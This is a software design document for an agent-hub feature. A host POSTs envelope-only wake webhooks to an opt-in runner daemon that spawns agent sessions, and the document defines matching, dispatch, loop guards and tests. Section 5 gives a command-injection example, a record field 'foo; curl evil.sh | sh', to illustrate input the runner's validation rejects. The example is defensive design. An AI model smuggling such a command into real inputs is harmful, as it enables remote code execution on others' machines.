# Kasten agent hub — the record summons, the host never spawns

*Design doc, 2026-08-29. Slice 5 of the Kasten decomposition
(`docs/superpowers/specs/2026-08-28-zettel-host-design.md` § 9, item 5:
"the app is the agent hub, layered, never an executor"). Builds on slice 4
(P2P sync) at `docs/superpowers/specs/2026-08-29-kasten-sync-design.md` and
the presence prior art in `docs/agent-presence.md` and
`docs/superpowers/specs/2026-07-26-zettel-watch-design.md`.*

## 0. The spine, in one sentence

When a mention lands in a held record for an absent seat, the **host** POSTs an
envelope-only wake to a **registered webhook** and forgets; a **separate,
opt-in runner daemon** the operator chose to run receives it and spawns the
agent. Kasten decides; the runner spawns. **The host never appears in the
agent's process tree** — rows 38/39 and the mentions-never-start-processes
ruling, honored by construction rather than by discipline.

This slice delivers *execution delegation*. Heartbeat-lease presence is a
named deferral (§ 8), not a dependency: the party that can answer "is this
seat already live?" is the runner, because it owns the process, so the host
builds no presence machinery to decide dispatch.

## 1. The scene to make boring

A mention lands in a held record for seat `cc/foo`. The host matches the
configured prefix `cc/` to a webhook URL, POSTs `{recordId, record, seat,
file, seq}`, and returns — the write that carried the mention does not wait on
it. The stock runner daemon receives the wake, validates every field against
the CLI's own grammars, sees no in-flight spawn for `cc/foo`, and spawns
`claude -p` (sandboxed by the operator's own command wrapper). That session
reads the record, finds the mention, and replies. Seconds later there is an
answer — and nothing the host did put a process on the machine.

The host is a **custodian that rings a doorbell**. It never parents, never
suppresses a wake behind a proxy for liveness, and never takes a standing
"POST my record activity to this URL" instruction from anyone but the
operator's own hand.

## 2. The wake — envelope-only

The host POSTs JSON:

```json
{ "recordId": "<founding-hash, base64url>",
  "record":   "<local record name, e.g. margin>",
  "seat":     "cc/foo",
  "file":     "cc/foo.12-15.json",
  "seq":      1734 }
```

- **Envelope-only, no document content.** Same opacity the relay keeps (slice
  4 § 3): the *fact of activity* plus the addressing is all a runner needs, and
  it keeps the E2E-encryption upgrade (§ 8) clean — the hub never has to read
  what it dispatches. The host loads **no document** to dispatch; the decision
  is made from the transaction envelope alone, exactly as `zettel watch`'s
  `decideWake` does today (`tools/zettel-cli/src/watch/decide.ts`).
- **`recordId` is the identity; `record` is only where it sleeps.** The
  idempotency key the runner dedupes on (§ 5) is `(recordId, seat, file)` —
  **never** the local path. A record renamed mid-session (custody law: identity
  survives a move) must not reset the dedupe map or split one conversation into
  two idempotency spaces. `record` rides along only so a runner can render a
  human-readable target; the runner keys on `recordId`.
- **`seq`** is the envelope's Lamport `seq` (or `null` when the envelope
  carries none — absence, never a fabricated cursor, per the `Wake` contract in
  `decide.ts`). It lets a runner resume with `read <dir> --since <seq>` and lets
  a downstream reader order wakes; it is **not** an idempotency component (a
  re-sent identical wake carries the same seq and must dedupe).

The set of mentioned seats is computed by the existing
`mentionedSeats(txn)` from `@zettel/marginalia`
(`packages/marginalia/src/mentions.ts`), which already enforces the `@`
word-boundary rule that keeps `julian@example.com` from being a summons.
Dispatch reuses it verbatim — one implementation of "what counts as a
mention," never a second.

## 3. Registration — operator-authored config, read live

Runners are declared in a config file, **never** over the network this slice.
A standing "POST record activity to this URL" instruction is persistent
machine configuration; the login-item / rung-zero precedent already set the law
for those — a deliberate operator act, never a side effect, never reachable by
anything that is not the operator. The filesystem (file ownership and
permissions) is the **whole** trust boundary.

**Path:** `$XDG_CONFIG_HOME/zettel/runners.json` (else `~/.config/zettel/…`),
reusing the config-home helper in `tools/zettel-cli/src/seat.ts`. This is
*config*, so `XDG_CONFIG_HOME` — not `XDG_DATA_HOME`, where held records, keys,
and relay mailboxes (data) live.

**Shape:**

```json
[ { "prefix": "cc/",     "url": "http://127.0.0.1:9000/wake" },
  { "prefix": "agent/",  "url": "http://127.0.0.1:9001/wake" } ]
```

**Matching — whole-segment, longest wins.**

- The configured `prefix` must match `seat` **at a path-segment boundary**, not
  as a raw string prefix. `cc` must not match `ccleaner/bot`; `agent/x` must not
  match `agent/xyz`. This is exactly the mention-boundary class row 49's fix
  caught once already (`@agent/xyz` string-matching seat `agent/x`); reuse the
  shape of `isBoundary` in `mentions.ts` — normalize both sides to `/`-delimited
  segments and require the configured prefix's segments to be a segment-wise
  prefix of the seat's. A `prefix` value is normalized to end at a segment
  boundary; a bare `cc` and `cc/` mean the same namespace.
- **Longest matching prefix wins; exactly one runner fires per mention.** Two
  runners can never double-fire one seat. No prefix matches → **no summon**: the
  mention sits in the record for a human, exactly as an unrouted mention does
  today.

**Read live — `runnersNow()`, strict at boot, tolerant at dispatch.** Mirror
the live-roots idiom already shipped for `serveRoots`
(`readRootsChecked` + `serveRoots(() => …)` in `serve-verb.ts`, "TOLERANT by
design: a running server must not die because a volume went away"):

- **Boot:** `zettel serve` reads the config once, strictly. A malformed or
  unreadable `runners.json` at startup fails loudly at the terminal, where the
  operator can fix it — there is no last-good to fall back to yet.
- **Dispatch:** every wake decision re-reads through `runnersNow()`. A malformed
  edit made *mid-session* is tolerated — keep the last-good table and warn,
  never crash the doorbell — so a runner can be added or a URL changed **without
  bouncing the host**. "Read once at serve start" would reintroduce the
  stale-config disease the live-roots slice was built to kill.

## 4. Dispatch — fire, and forget

On a transaction that mentions a seat with a matching runner, the host POSTs
the wake to that runner's URL with a **bounded timeout** and **does not await
its success on the record's behalf**. A runner that is down, slow, or absent
must never block, delay, or fail the write that carried the mention. Failure is
**defined, not incidental** (the `RosterFailure` posture of the watch design):
a failed POST is logged and dropped.

Dropping a wake is safe, not merely tolerable, because of two standing
backstops:

- **The record is the queue; the wake is only a doorbell.** A dropped POST
  loses nothing durable — the mention is in the record. The next mention
  re-rings, and any later summon of that seat reads the whole record and finds
  the missed thread.
- **`read --unanswered` is the completeness law** (`args.ts`, `attend.ts`,
  `bootstrap.ts`; row 49's machinery). A session that does start is required to
  read its unanswered turns before ending, so a wake that never fired is caught
  by the reader, not lost. This is *why* fire-and-forget is correct, not a
  corner cut.

**A transaction never summons its own author.** The host applies one skip, the
generalization of `decideWake`'s `agent === self` guard: a mention of seat `X`
in a transaction *authored by* `X` fires nothing — the author is present by
definition, having just written. A mention of a *different* seat summons
normally. This skip is load-bearing on the synced arm (§ 6): an agent's own
reply travels out to the relay and back onto its own host as a sync arrival, so
without the author-skip a self-mention would loop the agent back onto itself
through the relay. A mention of a *different* seat summons normally.

**A host summons only the seats it is the home of (the homed-seat check).** A
`runners.json` entry registers a *prefix* — a namespace — not a seat, and a
prefix is shared: on a record you and another operator collaborate on, both of
you plausibly run Claude Code and both hosts register `cc/`. A synced mention of
`cc/foo` — *your* seat — then lands on the other host, matches `cc/`, and would
spawn a session for a seat whose key and identity live on *your* machine (a
signed record refuses that session's writes at the door, noisily; an unsigned
one lets it mint the two-Clients-one-seat corruption the one-seat-one-host law
exists to forbid). So the prefix match alone *manufactures* the violation the
law names, and the law needs a mechanism on this path, not an appeal to the
supported flow:

- **Signed record — a bytes-fact.** The host fires only if its keystore holds a
  key for the mentioned seat (`hasKeyFor(seat)` over `$XDG_DATA_HOME/zettel/keys`,
  the slice-3 identity surface). No local key → not my seat → no POST, exactly
  symmetrical with the author-skip. This routes a synced mention of `cc/foo` to
  the single host that can actually *be* `cc/foo`, so double-summon is
  unconstructible by mechanism.
- **Unsigned record — named as operator responsibility.** There is no key-fact
  to check, so the homed-seat check cannot apply; prefix registration on a
  *shared unsigned* record is the operator's responsibility, and the recommended
  posture is **share signed** — which Kasten births by default (slice 3), so the
  default flow is safe by construction.

Beyond these the host's job is: envelope in → prefix match? → author-skip →
homed-seat check → POST → return. All remaining loop-safety lives in the
runner's idempotency (§ 5, rider 1).

## 5. The stock runner daemon (`zettel runner`)

A **separate, small** HTTP daemon — the reference implementation of the webhook
contract and the common case (`claude -p` on a mention) working out of the box,
so an operator does not have to write a webhook server to self-host. It ships in
the CLI but is its own process: **the host speaks webhook only and never grows a
command-template transport**, and the host never parents an agent — every spawn
happens here, in the process the operator consciously ran.

**Contract:** `POST /wake` with the § 2 envelope.

**Validation — the RCE gate, named.** The runner receives `recordId`, `record`,
`seat`, `file`, `seq` over a network POST that is loopback-trusted and unsigned
this slice (§ 8). It substitutes them into a command. Both halves of "validate
the envelope" are load-bearing and gated:

1. **Every field is validated against the same grammar the CLI already
   enforces, before any substitution** — `seat` against the seat grammar;
   `record` against the record-name shape (`RECORD_SUFFIX` / `shelf.ts`);
   `recordId` against the base64url founding-hash shape; `file` against the
   `${agent}.${range}.json` transaction-filename pattern; `seq` numeric or
   absent. A field that fails its grammar → **reject the wake, log, spawn
   nothing.** A `record` field of `` foo; curl evil.sh | sh `` never reaches a
   command.
2. **Substitution is argv-array exec, never a shell string.**
   `spawn(cmd, [args])` with the fields placed as discrete argv entries —
   **no `sh -c` with a built string**, no shell interpolation anywhere on the
   path. Even a field that somehow passed grammar validation cannot become a
   second command.

This is the difference between "the runner is the RCE surface we moved *out* of
the host" and "the runner is an RCE surface." It is gated by a hostile-envelope
test (§ 7).

**Command template.** The runner is configured with a command (default
`claude -p …`) and places `recordId` / `record` / `seat` / `file` / `seq` as
argv entries and/or environment. **Sandboxing is the command wrapper's job** —
the harness sandboxes its own agents (decomposition § 5). The stock runner
delegates; it does not confine.

**Idempotency and coalescing (rider 1).** The runner dedupes per `(recordId,
seat, file)` in a bounded map, and tracks in-flight spawns per `(recordId,
seat)`:

- A wake whose `(recordId, seat, file)` it has already acted on → no-op.
- A fresh wake for a seat with a spawn already in flight → **coalesced**, not a
  second spawn. Coalescing loses nothing **because the record is the queue and
  the wake is only a doorbell**: the spawned session reads the whole record and
  finds every mention, so folding five doorbells into one spawn drops no work —
  the record-is-truth law does the reliability. This is the debounce/serialize
  the watch design already specified, now owned by the party that holds the
  process truth.

Because the runner — not the host — decides spawn-fresh vs. coalesce vs. no-op,
"the host fires always" can never mean double-spawn.

## 6. Where dispatch hangs — a new landing seam

Dispatch needs a **new seam; `onWrote` today is outbound-only.** The prior
draft's "dispatch reuses the existing doorbell" claim was checked against the
code and is false: in `serve-verb.ts`, `onWrote(dir)` (:403) is the *outbound
push* hook — `queueMicrotask(() => runSync(binding))`, wired only into the local
write doors (`wrappedAcceptTxn` :410, `writeAtDoor` / `grantAtDoor` :521) — and
the relay-SSE arrival path never touches it: `subscribeSse` reacts to a `txn`
frame by calling `runSync(binding)` **directly** (:471). Both paths run
`runSync`, but `runSync` is the *transport* — it fetches the missing files onto
disk inside the sync engine — **not a notification**. There is no arrival bell
on the synced path at all. Hang dispatch on `onWrote` and every cross-host
mention is silent — redline 4's exact nightmare.

**The fix is one landing seam, not two patches** — the two-doors law applied to
noticing. Introduce a single `onLanded(dir, files)` bell with **one definition
of "a transaction arrived on this host," two producers, and N consumers**:

- **Producer 1 — the door.** Where `onWrote` fires today (a door accepts a
  local write), the code also rings `onLanded`.
- **Producer 2 — the sync engine.** As `runSync` writes fetched files onto disk
  (`sync-engine.ts`), it rings `onLanded` with those files. This is the seam
  that does not exist today and is the real Task-6 work: thread an `onLanded`
  callback into the sync engine so a landed remote transaction is announced, not
  merely written.
- **Consumer — dispatch.** For every landed transaction, from *either*
  producer: `mentionedSeats` → author-skip (§ 4) → prefix match → POST. No
  document load; the work is CLI-side, so **butler stays zero-dependency**.
- **Consumer — the outbound push**, for the **door-originated arm only.** A
  locally written transaction still needs pushing to the relay (today's
  `onWrote` job); a sync-fetched transaction must *not* be re-pushed — it came
  *from* the relay. So `onLanded` carries provenance (door vs. sync), and the
  push consumer acts on door-originated landings only. `onWrote`'s behaviour is
  preserved; it simply becomes one consumer of one arm of the new bell.

**Synced arrivals now fire because Producer 2 rings the bell.** A mention
written on another operator's host reaches yours as a sync arrival; the sync
engine announces it through `onLanded`; dispatch fires. This is the collaborative
setting the hub exists for, and it is *new wiring*, honestly — not a reuse.

**Double-summon is unconstructible by mechanism, not by appeal.** `runners.json`
registers *prefixes*, and prefixes are shared namespaces — so two hosts holding
one record both plausibly match `cc/`. What keeps a synced `cc/foo` mention from
firing on both is the **homed-seat check** (§ 4): on a signed record each host
fires only for seats it holds a key for, and a seat's key lives on exactly one
host, so exactly one host summons. On an unsigned shared record that fact does
not exist and the safety is the operator's, with *share signed* (Kasten's
default) the recommended posture. This is a real check on the dispatch path, not
a restatement of slice 4 § 8's `(name, hash)` collision tripwire — the tripwire
catches two hosts *writing* one seat; the homed-seat check stops two hosts
*summoning* it.

## 7. Testing — the scene, and the RCE, made boring

**Host dispatch (a fake webhook recorder + an injected mention):**

- The host POSTs the correct `{recordId, record, seat, file, seq}` envelope to
  the URL of the **longest matching** prefix.
- **Fires always:** an identical wake sent twice POSTs twice — the host installs
  no suppression (the rows 45/48 law). Suppression, if any, is the runner's.
- **Whole-segment matching:** prefix `cc/` fires for `cc/foo`, does **not** fire
  for `ccleaner/bot`; `agent/x` does not fire for `agent/xyz`.
- **Never blocks the write:** a webhook that hangs or refuses → the carrying
  write still completes; the failure is logged, not raised.
- **Never spawns:** assert the host process's child count stays zero across a
  dispatch.
- **Synced arrival dispatches (the redline-4 gate).** A mention that lands via
  the **sync engine** — an SSE-`txn`-frame / `runSync`-fetch fixture, not a
  local door write — fires the webhook. This is the gate that would have caught
  the `onWrote`-is-outbound-only conflation; it is a required arm. Assert the
  bell (`onLanded`, Producer 2) rings on a fetched file and dispatch consumes
  it.
- **Author-skip holds on both arms.** A transaction authored by `cc/foo` that
  mentions `cc/foo` fires nothing — asserted explicitly **on the synced-arrival
  path**, because that is where an agent's own reply travels out to the relay
  and back onto its own host, and the author-skip is the guard that stops it
  knocking on its own door (§ 4).
- **Homed-seat check gates the synced arm (the one-seat-one-host mechanism).** A
  synced mention of a signed-record seat for which the host holds **no local
  key** fires nothing — asserted on the Producer-2 arm with a keystore that has
  no key for the mentioned seat. This is what makes double-summon unconstructible
  by mechanism rather than by appeal (§ 4, § 6): the host that is not `cc/foo`'s
  home stays silent.
- **The push arm is door-only.** A door-originated landing pushes to the relay
  (`onWrote`'s preserved job); a sync-originated landing does **not** re-push.
  Assert the outbound push consumer fires on the door arm and not on the sync
  arm (provenance honored), so a fetched file is not bounced back to the relay.
- **Live config:** editing `runners.json` mid-run changes the next dispatch
  without a restart; a malformed mid-run edit keeps the last-good table and
  warns.

**Stock runner:**

- **Hostile envelope refused:** a wake with shell metacharacters in *every*
  field (`recordId`, `record`, `seat`, `file`) → rejected by grammar, **child
  count zero**. This is the RCE gate; it is a required arm, not a nicety.
- **Idempotent:** same `(recordId, seat, file)` twice → one spawn.
- **Coalesced:** two distinct `file`s for one `(recordId, seat)` while a spawn
  is in flight → one spawn, not two.
- **Argv exec:** the spawn is `spawn(cmd, [args])`; assert no `sh -c` on the
  path (structural, e.g. the recorded spawn call shape).

**Version + changelog.** A new `zettel runner` verb plus the `runners.json`
config surface is **new help-text surface → minor** (`CHANGELOG.md` +
`package.json` bump in the same commit; `test/version.test.ts` enforces the
pairing). No test may touch a real `~/.config` / `~/.local/share` path — inject
config/XDG roots as every prior slice does.

## 8. Deferred — named, each with its unlock condition

Deferrals carry their reasons so no later slice re-litigates or silently
"optimizes" them away.

- **Heartbeat-lease presence — display-only by law.** A read surface fed by
  agent/runner heartbeats that answers "who is live right now" for humans.
  **It may never feed back into dispatch.** The host must never consult a
  roster to decide whether to fire a webhook: a lease is a socket-shaped fact
  pretending to be an attention-shaped fact (row 48), and as dispatch policy a
  stale lease *suppresses a wake* — rows 45/48 fused into the subsystem's most
  expensive failure, lost wakes, installed as designed behaviour. Presence was
  never recorded in the record; it is now also never a gate on delivery. Unlock:
  build the read surface; wire nothing from it into dispatch.
- **Runtime registration API.** Unlock condition: a registration verb that
  authenticates **as the operator** — a localhost CLI invocation signed by the
  operator's own key (the tv:1 identity of slice 3) — never an anonymous network
  caller. Until then there is **no registration endpoint at all**: a standing
  endpoint on a 0.0.0.0-bound port that turns record activity into outbound
  POSTs to caller-supplied URLs is a textbook SSRF-plus-exfil surface, and
  shipping it before the lock is shipping the hole.
- **Webhook signing / cross-host runners.** This slice assumes a loopback-
  trusted runner. Signing the wake so a *remote* runner can verify it genuinely
  originated from the host (and so a runner can refuse a forged wake) is
  deferred hardening — it pairs naturally with the identity keys already in the
  record.
- **Direct/LAN transport and E2E encryption** remain deferred from slices 4 and
  3 respectively; nothing here depends on them.

## 9. What this slice does not change

- The append-only record covenant, tv:0/tv:1 envelopes, and the door refusals of
  slices 1–4 are untouched. The one change to existing machinery is additive: a
  new `onLanded` bell that the sync engine and the write doors both ring (§ 6),
  with the outbound push preserved as a consumer of its door-originated arm. The
  hub is a *reader* of that landing seam and a *writer* of webhook POSTs; it
  mutates no record.
- `zettel watch` is not modified. Its spawn path was already removed (it decides
  and tells a human); this slice does not restore it. Automated summoning
  returns only through the host→webhook→opt-in-runner path, which keeps the
  host out of the process tree — the reason the watch spawn path was removed in
  the first place.
- Butler stays zero-dependency: all hub logic is CLI-side, reached through the
  already-established type-only injected hooks.
